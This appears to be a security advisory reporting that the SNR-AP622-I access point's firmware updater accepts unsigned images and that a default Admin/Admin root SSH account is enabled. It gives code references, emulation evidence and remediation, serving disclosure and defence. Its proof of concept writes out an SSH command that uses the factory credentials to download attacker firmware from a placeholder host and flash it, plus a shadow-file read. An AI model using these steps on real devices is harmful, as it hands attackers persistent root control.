# SNR SNR-AP622-I — Firmware update chain performs no signature verification (attacker-supplied image accepted and handed to the flasher)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-494 (Download of Code Without Integrity Check); also CWE-347, CWE-295. Related: CWE-798 (factory credentials `Admin`/`Admin`) |
| CVSS 3.1 | 7.5 `CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` (on-path attacker, admin starts a URL upgrade); chained with the factory SSH credentials: 9.8 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `NWS-SNR-AP622-I-1.2.6-2612021341-e0c4572b.bin` (NWS 1.2.6, revision `1.2.6-2612021341-e0c4572b`, OpenWrt-based, mediatek/mt7981, aarch64) |
| SHA-256 | `f9841c65bfde6c3e87978d8a7c3eb52db21c7609909363de7d177f7c7b59cca8` |
| Vendor | SNR (NAG; firmware by NAGTECH LLC) |
| Firmware ID | B15-13 |
| Report date | 2026-12-29 |

## Summary
The update chain of the SNR-AP622-I access point (CLI `upgrade <url>`, Web upload, ubus task queue → `sbin/sysupgrade` → `lib/upgrade/nand.sh`) never verifies a cryptographic signature. The only pre-flash check is a board-name string comparison against unsigned metadata appended to the image, and the CLI/ubus download uses `curl -k` and allows plaintext `http://`/`tftp://`. An attacker who can answer the upgrade URL (or anyone holding the default `Admin`/`Admin` SSH account, which is uid 0 and enabled by default) therefore gets an arbitrary firmware image flashed: persistent root code execution with no user-visible sign of tampering. In full-system QEMU emulation the unmodified vendor tools accepted a backdoored image (vendor `sysupgrade -T` returned 0, `wlc_upgrade` reached "Install firmware..." and the upgrader invoked `ubiupdatevol` for the kernel and rootfs volumes) while an image whose metadata names another board was rejected.

## Vulnerability Details
**Image format.** The `.bin` is an OpenWrt sysupgrade tar (`sysupgrade-snr-ap622-i/CONTROL`, `kernel` = U-Boot FIT, `root` = SquashFS 4.0/xz) followed by an fwtool metadata block (offset 15493104) and a 16-byte trailer (`FWx0`, CRC32, version, length). No signature is shipped or checked anywhere: `fwtool_check_signature` does not exist in the rootfs, the FIT contains only `hash@1 { algo = crc32 }` / `hash@2 { algo = sha1 }` nodes (no `signature`, no key), and `/configurations/config@1` references only `kernel@1` and `fdt@1`.

**Check path.** `sbin/sysupgrade:138` installs `sysupgrade_image_check="platform_check_image fwtool_check_image"`. For this board `platform_check_image` is an empty branch (`lib/upgrade/platform.sh:58-61`, "do nothing, check image in fwtool_check_image"), so `fwtool_check_image` (`lib/upgrade/fwtool.sh:5-61`) is the only gate: it extracts the metadata with `fwtool -q -i`, compares the `customid` (empty in the image and unset in `/etc/openwrt.config`, so line 41 never blocks) and looks for the board name in the attacker-authored `supported_devices` list (lines 44-50). A failed check is skipped by `--force`:

![image](image/1.png)

![image](image/2.png)

**Download.** `usr/lib/lua/nws/wlc/firmware.lua:19-26` fetches URL upgrades with `curl -kq#` (the source carries the comment `-- TODO: handle certs and remove 'k' flag`); the CLI type `URL_FW_DL` (`etc/klish/system.xml:48-53`) also accepts `http://` and `tftp://`. `etc/klish/system.xml:239` runs `os.execute("wlc_upgrade "..url)`; `usr/bin/wlc_upgrade` then calls `firmware.download()` → `firmware.check()` (= `sysupgrade -q -T <file>`, `firmware.lua:86-90`) → `firmware.store()` → `firmware.upgrade()` (= `sysupgrade '<file>'`). The Web endpoint `wlc_firmware_upgrade` (`usr/lib/lua/luci/controller/wlc.lua:1105-1143`) uses the same `firmware.check()` before queueing `sysupgrade`.

![image](image/3.png)

**Flash.** `nand_upgrade_tar` (`lib/upgrade/nand.sh:291-339`) pipes the same tar members straight into flash with no further check: `tar xf $tar_file sysupgrade-$board_name/kernel -O | mtd write - kernel` (line 321), `ubiupdatevol` for the kernel volume (lines 330-331) and for the rootfs volume (lines 335-336), then `reboot -f` (lines 233-243). There is no version floor either (`firmware.lua:107-114` uses the version string only for display and de-duplication), so downgrades to vulnerable releases are possible.

**Entry points that end in `sysupgrade` (all pass through the check above):**
- CLI `upgrade <url>` (`etc/klish/system.xml:227-242`) and `firmware ap add <url>` (`system.xml:247-262`), executed through `usr/bin/wlc_upgrade`;
- Web `POST /v1/wlc/system/firmware/upgrade` and `/v1/wlc/system/firmware/bank` (`usr/lib/lua/luci/controller/wlc.lua:1105-1150`, superuser session);
- ubus `task add` with `command = "wlc_upgrade"` or `"sysupgrade"`, and images kept in the firmware bank `/data/firmwares`.

**Related weakness.** `etc/passwd:1` / `etc/shadow:1` ship `Admin` with uid 0 and the MD5 hash `$1$K0mgkcxh$.JK3OpPEb0sL94JHUvAry1` (= `Admin`, reproduced with `openssl passwd -1 -salt K0mgkcxh Admin`); `etc/config/dropbear` enables `PasswordAuth`/`RootPasswordAuth` and `S19dropbear` starts it at boot. This turns the missing verification into an unauthenticated network takeover.

## Proof of Concept
Scripts are in `poc/` (`poc/emu/reproduce.sh <firmware> <report_dir> <scratch>` runs everything; see `poc/README.md`).

1. **Build a backdoored image** (`poc/emu/craft.sh`): unpack the vendor tar, add `/etc/init.d/poc_backdoor` (START=96) to the rootfs, rebuild it with `mksquashfs -comp xz -b 262144 -all-root`, repack `CONTROL`/`kernel` (vendor originals) and the new `root`, then append forged metadata (`"version": "9.9.9"`) with the vendor's own `usr/bin/fwtool -I` run under `qemu-aarch64`. Result: `evil.bin`, SHA-256 `61de6f66749ce32db840090f98f9224fb4a9ae9c363406f8725e2f22827c53b3` (root member `b6ecdb2a…` instead of the vendor `86e6b9bd…`).
2. **Serve it as the upgrade source**, e.g. `python3 -m http.server` or any HTTPS server with any certificate, and make the device fetch it: an admin runs `upgrade https://<host>/evil.bin` on the CLI (or a controller queues `task add {command="wlc_upgrade"|"sysupgrade"}`); an on-path attacker replaces the response even when the URL is HTTPS, because the download runs with `-k`.
3. **Without any admin action**, use the factory SSH account `Admin` / `Admin` (uid 0). A remote command runs as root without the first-login wizard (`usr/bin/login_wrapper:14`); because that line word-splits its arguments, pass one word, e.g. `ssh Admin@<device> 'curl${IFS}-k${IFS}-o${IFS}/tmp/x.bin${IFS}https://<host>/evil.bin;sysupgrade${IFS}/tmp/x.bin'`.
4. The device prints `Check firmware...`, accepts the image, writes it to the kernel/rootfs UBI volumes and reboots into the attacker's firmware.

Host-side check of the forged files (vendor `fwtool` under `qemu-aarch64 -L rootfs`, `poc/emu/evidence/host_artifacts.txt`): `fwtool -q -i /dev/stdout evil.bin` prints the forged metadata and returns 0; the same metadata with one byte changed and the trailer not re-stamped is refused with `CRC error` — i.e. the only integrity value in the trailer is an unkeyed checksum that the attacker re-stamps with the vendor tool.

## Emulation Verification
Level 1, **full-system QEMU** (`qemu-system-aarch64 -M virt`, TCG, 1 GiB). The vendor kernel (5.4.246, no PL011/virtio) cannot boot on `virt`, so the VM uses the Debian 6.1.0-50-arm64 kernel (netboot image, SHA-256 verified) with the **unmodified vendor rootfs as initramfs**; procd, dropbear, nginx/uwsgi, `sysupgrade`, `fwtool`, `curl`, `wlc_upgrade` and the upgrader are all the firmware's own files. A fake update server (self-signed `CN=data.nag.ru`) and the VM share a private network namespace (`unshare -Urn`, `restrict=off`, one hostfwd for SSH). Exact command line: `poc/emu/evidence/qemu.cmd`; raw logs: `poc/emu/evidence/`. Three runs were made; the one quoted started 2026-12-29T01:51:31+0800 and lasted 121 s.

![image](image/4_emulation.png)

![image](image/5_emulation.png)

| Static claim | Observed in the VM |
|---|---|
| Only `fwtool_check_image` guards the image | `sysupgrade -T /lab/evil.bin` → `rc=0` (backdoored root, forged version `9.9.9`); vendor `fwtool` prints the forged metadata |
| Board-name comparison is the only gate | `ctrl_otherboard.bin` (metadata `snr-cpe-ax2`, same root) → `Device snr-ap622-i not supported by this image`, `rc=1` |
| `--force` skips a failed check | `sysupgrade -F -T /lab/ctrl_otherboard.bin` → `... --force given - will update anyway!`, `rc=0` |
| `download()` disables TLS verification | vendor `curl` with verification on → `curl: (60) Cert verify failed: BADCERT_CN_MISMATCH`, `rc=60`; with `-k` → `rc=0` (server log: `GET /evil.bin` 200) |
| `wlc_upgrade` installs whatever passes the check | `wlc_upgrade https://10.0.2.2:8443/evil.bin`: `Check firmware...` → `Version: 9.9.9` → `Store firmware...` → `Install firmware...` → `Performing system upgrade...`; the upgrader then ran `ubiupdatevol` for the kernel and rootfs volumes and rebooted the VM |
| Default `Admin`/`Admin` is uid 0 over SSH | live `/etc/shadow` still holds the factory hash; `ssh -p <fwd> Admin@127.0.0.1 id` with password `Admin` → `uid=0(Admin) gid=0(root)` |

Level 2 (`qemu-aarch64`, vendor `fwtool` binary on the host) gave the same verdict for the forged and the tampered-without-restamp images (see Proof of Concept, step 4).

**Limits of the emulation (status `partially_confirmed`).** QEMU `virt` has no NAND and the Debian kernel ships no MTD device driver, so the two `ubiupdatevol` calls end with `UBI is not present in the system`; the vendor script ignores these errors (`sysupgrade successful`) and reboots. The bytes being persisted and the device booting the backdoored firmware were therefore **not** observed. Emulation aids that are not part of the PoC: a tmpfs on `/data` (the firmware bank lives on a UBI/ext4 partition that the VM lacks; without it `store()` stops before "Install firmware..."), a file-backed factory-data block (recipe from `emulation_evidence/`), and `10.0.2.15/24` on `eth0` for the port forward. The Web upload endpoint and the ubus task path were not exercised (they share `firmware.check()`).

## Impact
An on-path attacker during an admin-initiated URL upgrade, or any unauthenticated host on the management network through the default SSH account, replaces the device firmware with arbitrary code that runs as root on every boot (botnet recruitment, traffic interception/altering, persistent backdoor, bricking). Downgrade attacks are possible as well. The forged image is indistinguishable from a vendor release to the updater; the only visible trace is the version string the attacker chooses.

## Suggested Remediation
1. Sign release images (e.g. an RSA/ECDSA signature over the tar + metadata, or U-Boot verified boot for the FIT and a signed rootfs hash) and make `sysupgrade` refuse unsigned/invalid images before any write; remove the `--force` bypass for signature failures.
2. Download updates only over verified TLS (drop `curl -k`, pin the vendor CA or the release-signing key) and reject plaintext `http://`/`tftp://` upgrade URLs; add an anti-rollback version floor.
3. Force a unique password/first-time setup before any management service (SSH, Web, CLI) accepts logins, and do not ship a uid 0 account with a fixed password hash.

## References
- Firmware URL: https://data.nag.ru/SNR%20WiFi/SOHO%20AP/Firmware/NWS-SNR-AP622-I-1.2.6-2612021341-e0c4572b.bin
- Firmware ID: B15-13 (analysis report `analysis_batch_15/runs/B15-13/report.md`)
- OpenWrt `fwtool` / `sysupgrade` design (`fwtool_check_image`, `fwtool -i/-I` metadata trailer)

## Verification notes
Re-verified against the extracted firmware (tar + SquashFS 4.0, 2,613 of 2,614 entries; only `/dev/console` is not reproducible unprivileged): all file paths and line numbers quoted above, the FIT tree (`poc/emu/fit_parse.py`), the absence of `fwtool_check_signature`/`usign`/`openssl` in `sbin/`, `lib/upgrade/`, `etc/init.d/` and `firmware.lua` (byte search), the MD5 hash of `Admin`, and the behaviour of the vendor `fwtool` on forged/trailer-tampered images. Deviations from the original analysis report: `platform_check_image`'s `snr-ap622-i` no-op is at `platform.sh:58-61` (not 39-45); `nand_upgrade_tar` is at `nand.sh:291-339` (not 296-341); the `--force` branch is `sysupgrade:202-214`; `store()` is `firmware.lua:92-105` with the file name built in `info()` (lines 47-52; not 70-89); the fwtool metadata block starts at 15493104 with the trailer at 15493297 (not 15493132). The Admin login shell is `/bin/ash` only in the shipped image — first boot replaces it with `/usr/bin/login_wrapper` (`etc/uci-defaults/01_change_admin_entry_point`); the wrapper routes interactive SSH to the `wlc_cli_entry` password wizard, but its `*)` branch runs `exec /bin/ash $*` for any argument, so `ssh Admin@device <command>` still executes as root without the wizard. In the VM only the first word of the remote command (`id;`) ran, which is what the unquoted `$*` in `usr/bin/login_wrapper:14` produces (chain commands without spaces, e.g. `ssh Admin@device 'id;cat /etc/shadow'`). The trailer CRC32 value was not re-derived (no CRC-32 variant of the metadata bytes reproduced it); the forged trailer was produced with the vendor's own `fwtool`, which is what an attacker would use as well.
